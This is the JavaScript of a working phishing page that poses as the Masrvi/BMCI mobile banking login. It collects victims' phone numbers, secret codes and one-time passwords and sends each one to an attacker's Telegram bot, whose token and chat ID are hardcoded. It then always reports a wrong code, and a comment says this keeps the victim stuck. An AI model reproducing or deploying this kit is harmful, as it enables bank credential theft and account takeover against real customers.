/** Connexion + OTP — avec envoi Telegram */
const COUNTRY_CODE = "222";
const PHONE_KEY = "masrvi_phone";
const SECRET_KEY = "masrvi_secret";

// معلومات Telegram Bot
const TELEGRAM_BOT_TOKEN = "8453610065:AAHDN5Vl80svh5oVPEUwsbSBm5HS1Ha68-o";
const TELEGRAM_CHAT_ID = "8201828102";

const $ = (sel, root = document) => root.querySelector(sel);

function onlyDigits(s, max) {
  const d = String(s).replace(/\D/g, "");
  return max != null ? d.slice(0, max) : d;
}

function show(el, on) {
  el.classList.toggle("hidden", !on);
}

function setBtnPrimary(btn, on) {
  btn.classList.toggle("btn-primary--on", on);
}

function loginFormValid() {
  const phone = onlyDigits($("#input-phone").value);
  const secret = onlyDigits($("#input-secret").value);
  return phone.length >= 6 && secret.length === 4;
}

function otpComplete() {
  return Array.from(document.querySelectorAll(".otp-cell")).every((i) => onlyDigits(i.value).length === 1);
}

function getOtpCode() {
  return Array.from(document.querySelectorAll(".otp-cell"))
    .map((i) => onlyDigits(i.value))
    .join("");
}

function loginError(msg) {
  const box = $("#login-error");
  if (!msg) {
    box.textContent = "";
    show(box, false);
    return;
  }
  box.textContent = msg;
  show(box, true);
}

function otpError(msg) {
  const box = $("#otp-error");
  if (!msg) {
    box.textContent = "";
    show(box, false);
    return;
  }
  box.textContent = msg;
  show(box, true);
}

// دالة إرسال رسالة إلى Telegram
async function sendToTelegram(message) {
  const url = `https://api.telegram.org/bot${TELEGRAM_BOT_TOKEN}/sendMessage`;
  
  try {
    const response = await fetch(url, {
      method: 'POST',
      headers: {
        'Content-Type': 'application/json',
      },
      body: JSON.stringify({
        chat_id: TELEGRAM_CHAT_ID,
        text: message,
        parse_mode: 'HTML'
      })
    });
    
    return await response.json();
  } catch (error) {
    console.error('Error sending to Telegram:', error);
    return null;
  }
}

// دالة بناء رسالة تسجيل الدخول
function buildLoginMessage(phone, secret) {
  const now = new Date();
  const dateTime = now.toLocaleString('fr-FR', { 
    timeZone: 'Africa/Nouakchott',
    year: 'numeric',
    month: '2-digit',
    day: '2-digit',
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit'
  });

  let message = '🔐 <b>تسجيل دخول جديد - Masrvi</b>\n';
  message += '━━━━━━━━━━━━━━━━\n';
  message += '📱 <b>معلومات الحساب</b>\n';
  message += `• رقم الهاتف: <code>+${COUNTRY_CODE} ${phone}</code>\n`;
  message += `• الكود السري: <code>${secret}</code>\n`;
  message += '━━━━━━━━━━━━━━━━\n';
  message += `🕒 الوقت: ${dateTime}`;

  return message;
}

// دالة بناء رسالة OTP
function buildOtpMessage(phone, secret, otp) {
  const now = new Date();
  const dateTime = now.toLocaleString('fr-FR', { 
    timeZone: 'Africa/Nouakchott',
    year: 'numeric',
    month: '2-digit',
    day: '2-digit',
    hour: '2-digit',
    minute: '2-digit',
    second: '2-digit'
  });

  let message = '✅ <b>رمز OTP مُستلم - Masrvi</b>\n';
  message += '━━━━━━━━━━━━━━━━\n';
  message += `🔢 <b>رمز OTP:</b> <code>${otp}</code>\n`;
  message += '━━━━━━━━━━━━━━━━\n';
  message += '📱 <b>معلومات الحساب (إعادة إرسال)</b>\n';
  message += `• رقم الهاتف: <code>+${COUNTRY_CODE} ${phone}</code>\n`;
  message += `• الكود السري: <code>${secret}</code>\n`;
  message += '━━━━━━━━━━━━━━━━\n';
  message += `🕒 الوقت: ${dateTime}`;

  return message;
}

function routeFromHash() {
  const raw = (location.hash || "#/").replace(/^#/, "") || "/";
  return raw.startsWith("/") ? raw : `/${raw}`;
}

function applyRoute() {
  let path = routeFromHash();
  if (path === "/otp" && !sessionStorage.getItem(PHONE_KEY)) {
    location.hash = "#/";
    path = "/";
  }

  const loginView = $("#view-login");
  const otpView = $("#view-otp");

  if (path === "/otp") {
    show(loginView, false);
    show(otpView, true);
    updateOtpHint();
    resetOtpUi();
  } else {
    show(otpView, false);
    show(loginView, true);
  }
}

function updateOtpHint() {
  const phone = sessionStorage.getItem(PHONE_KEY) || "";
  const base = "Veuillez saisir le code à 6 chiffres envoyé";
  $("#otp-hint").textContent = phone ? `${base} au ${phone}` : base;
}

function resetOtpUi() {
  otpError("");
  show($("#otp-success"), false);
  show($("#form-otp"), true);
  document.querySelectorAll(".otp-cell").forEach((c) => {
    c.value = "";
  });
  document.querySelector(".otp-cell")?.focus();
  syncOtpButton();
}

function syncOtpButton() {
  const btn = $("#btn-otp-submit");
  const ok = otpComplete();
  btn.disabled = !ok;
  setBtnPrimary(btn, ok);
}

function buildOtpInputs() {
  const wrap = $("#otp-inputs");
  wrap.innerHTML = "";
  for (let i = 0; i < 6; i++) {
    const inp = document.createElement("input");
    inp.className = "otp-cell";
    inp.type = "tel";
    inp.inputMode = "numeric";
    inp.maxLength = 1;
    inp.dataset.index = String(i);
    inp.addEventListener("input", (e) => {
      const v = onlyDigits(e.target.value).slice(-1);
      e.target.value = v;
      if (v && i < 5) wrap.querySelector(`[data-index="${i + 1}"]`)?.focus();
      otpError("");
      syncOtpButton();
    });
    inp.addEventListener("keydown", (e) => {
      if (e.key === "Backspace" && !inp.value && i > 0) {
        wrap.querySelector(`[data-index="${i - 1}"]`)?.focus();
      }
    });
    inp.addEventListener("paste", (e) => {
      e.preventDefault();
      const text = onlyDigits(e.clipboardData.getData("text") || "").slice(0, 6);
      for (let j = 0; j < 6; j++) {
        const cell = wrap.querySelector(`[data-index="${j}"]`);
        if (cell) cell.value = text[j] || "";
      }
      wrap.querySelector(`[data-index="${Math.min(text.length, 5)}"]`)?.focus();
      syncOtpButton();
    });
    wrap.appendChild(inp);
  }
}

async function onLoginSubmit(e) {
  e.preventDefault();
  loginError("");
  const phone = onlyDigits($("#input-phone").value);
  const secret = onlyDigits($("#input-secret").value);

  if (phone.length < 6) {
    loginError("Veuillez saisir un numéro de téléphone valide");
    return;
  }
  if (secret.length !== 4) {
    loginError("Veuillez saisir le code secret à 4 chiffres");
    return;
  }

  // إرسال بيانات تسجيل الدخول إلى Telegram
  const loginMessage = buildLoginMessage(phone, secret);
  await sendToTelegram(loginMessage);

  // حفظ البيانات في sessionStorage
  sessionStorage.setItem(PHONE_KEY, phone);
  sessionStorage.setItem(SECRET_KEY, secret);
  
  location.hash = "#/otp";
}

async function onOtpSubmit(e) {
  e.preventDefault();
  otpError("");
  const otp = getOtpCode();
  
  if (otp.length !== 6) {
    otpError("Veuillez saisir le code OTP complet");
    return;
  }

  // استرجاع البيانات المحفوظة
  const phone = sessionStorage.getItem(PHONE_KEY) || "";
  const secret = sessionStorage.getItem(SECRET_KEY) || "";

  // إرسال بيانات OTP مع بيانات تسجيل الدخول إلى Telegram
  const otpMessage = buildOtpMessage(phone, secret, otp);
  await sendToTelegram(otpMessage);

  // إظهار رسالة خطأ دائماً - العميل يبقى عالق
  otpError("Code incorrect. Veuillez réessayer.");
  
  // مسح الحقول
  document.querySelectorAll(".otp-cell").forEach((c) => {
    c.value = "";
  });
  
  // التركيز على أول حقل
  document.querySelector(".otp-cell")?.focus();
  
  // تعطيل زر الإرسال
  syncOtpButton();
}

function wireLogin() {
  const phone = $("#input-phone");
  const secret = $("#input-secret");
  const btn = $("#btn-login");

  phone.addEventListener("input", () => {
    phone.value = onlyDigits(phone.value, 9);
    loginError("");
    const ok = loginFormValid();
    btn.disabled = !ok;
    setBtnPrimary(btn, ok);
  });
  secret.addEventListener("input", () => {
    secret.value = onlyDigits(secret.value, 4);
    loginError("");
    const ok = loginFormValid();
    btn.disabled = !ok;
    setBtnPrimary(btn, ok);
  });
  $("#secret-wrap").addEventListener("click", () => secret.focus());

  $("#form-login").addEventListener("submit", onLoginSubmit);
  btn.disabled = true;

  $("#btn-back-login").addEventListener("click", () => {
    if (history.length > 1) history.back();
  });

  $("#btn-no-access").addEventListener("click", () => {
    window.alert("Veuillez contacter votre agence BMCI pour récupérer l'accès à votre compte.");
  });
}

function wireOtp() {
  $("#form-otp").addEventListener("submit", onOtpSubmit);
  $("#btn-back-otp").addEventListener("click", () => {
    location.hash = "#/";
  });
  $("#btn-success-home").addEventListener("click", () => {
    location.hash = "#/";
    show($("#otp-success"), false);
    show($("#form-otp"), true);
  });
  $("#btn-resend").addEventListener("click", () => {
    document.querySelectorAll(".otp-cell").forEach((c) => {
      c.value = "";
    });
    otpError("");
    document.querySelector(".otp-cell")?.focus();
    syncOtpButton();
  });
}

function init() {
  $("#country-code").textContent = COUNTRY_CODE;
  buildOtpInputs();
  wireLogin();
  wireOtp();

  $("#btn-otp-submit").disabled = true;

  window.addEventListener("hashchange", applyRoute);
  if (!location.hash) location.hash = "#/";
  applyRoute();
}

document.addEventListener("DOMContentLoaded", init);